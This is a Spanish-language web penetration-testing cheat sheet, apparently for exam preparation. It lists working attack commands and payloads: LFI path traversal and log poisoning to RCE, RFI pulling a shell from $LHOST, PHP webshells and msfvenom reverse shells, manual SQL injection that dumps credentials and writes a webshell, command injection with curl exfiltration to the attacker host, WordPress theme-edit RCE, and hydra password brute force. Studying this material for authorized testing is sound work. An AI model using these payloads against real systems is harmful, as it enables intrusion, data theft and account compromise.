# Comandos — Web

> ⚠️ Examen: **SQLmap y escáneres automáticos están prohibidos**. SQLi **a mano**. Burp Free, Nikto, gobuster/feroxbuster/ffuf **sí** están permitidos.

## Descubrimiento

```bash
whatweb http://$IP
curl -s http://$IP/robots.txt; curl -s http://$IP/sitemap.xml
curl -sI http://$IP                       # cabeceras (Server, X-Powered-By)
# Directorios + ficheros con extensiones
feroxbuster -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html,bak
gobuster dir -u http://$IP -w /usr/share/wordlists/dirb/common.txt -x php,asp,aspx,txt,html -b 403,404
# vhosts (si hay dominio)
ffuf -u http://$IP/ -H "Host: FUZZ.$DOMAIN" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 0
```
Mira siempre: código fuente, comentarios HTML, `.js`, `/.git/`, `backup.zip`, versión del CMS, paneles de login.

```bash
# Si hay /.git expuesto
git-dumper http://$IP/.git/ ./loot/gitdump
```

---

## LFI / RFI

```bash
# LFI básico
curl "http://$IP/page.php?file=../../../../etc/passwd"
curl "http://$IP/page.php?file=....//....//etc/passwd"          # bypass filtros
# PHP wrappers
curl "http://$IP/page.php?file=php://filter/convert.base64-encode/resource=index.php"
# Log poisoning → RCE (User-Agent con <?php system($_GET['c']); ?> y luego incluir el log)
curl -A "<?php system(\$_GET['c']); ?>" http://$IP/
curl "http://$IP/page.php?file=/var/log/apache2/access.log&c=id"
# RFI (si allow_url_include=On)
curl "http://$IP/page.php?file=http://$LHOST/shell.txt"
```
Diccionario de LFI: `/usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt`.

---

## Subida de ficheros (webshell)

```bash
# Webshell PHP mínima
echo '<?php system($_GET["c"]); ?>' > cmd.php
# Bypass de extensión: cmd.php.jpg, cmd.pHp, cmd.phtml, cmd.php5, doble extensión, Content-Type en Burp
# Reverse shell PHP
cp /usr/share/webshells/php/php-reverse-shell.php shell.php   # edita $ip y $port
```
- Encuentra dónde cae el fichero (`/uploads/`) y ejecútalo.
- ASP/ASPX en IIS: `msfvenom -p windows/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f aspx > shell.aspx`.

---

## SQL Injection (manual)

```bash
# Detección
' OR '1'='1       -- login bypass
' ORDER BY 1-- -  # sube hasta error → nº de columnas
' UNION SELECT 1,2,3-- -
' UNION SELECT NULL,@@version,database()-- -
# Enumeración (MySQL)
' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,concat(user,0x3a,password),3 FROM users-- -
# RCE / lectura de ficheros
' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3-- -
' UNION SELECT 1,'<?php system($_GET["c"]);?>',3 INTO OUTFILE '/var/www/html/sh.php'-- -
```
Blind (booleana/temporal): `' AND 1=1-- -` vs `' AND 1=2-- -`; `' AND SLEEP(5)-- -`.

---

## Command injection

```bash
; id            | id            `id`          $(id)
%0a id          & ping -c1 $LHOST
# Exfiltrar si no ves salida: ; curl http://$LHOST/$(whoami)
```

---

## CMS

```bash
# WordPress
wpscan --url http://$IP --enumerate u,ap,at --api-token <TOKEN>
wpscan --url http://$IP -U admin -P /usr/share/wordlists/rockyou.txt
# tras login admin → editar 404.php del tema → RCE
# Drupal
droopescan scan drupal -u http://$IP
# Joomla
joomscan --url http://$IP
```

---

## Autenticación web — fuerza bruta

```bash
# POST form (ajusta el :F= al mensaje de error real)
hydra -l admin -P /usr/share/wordlists/rockyou.txt $IP http-post-form \
  "/login.php:username=^USER^&password=^PASS^:F=Invalid"
# Basic auth
hydra -L users.txt -P pass.txt $IP http-get /admin/
```
> Captura la petición con **Burp** (`Ctrl+R` → ver parámetros exactos) antes de montar el hydra.
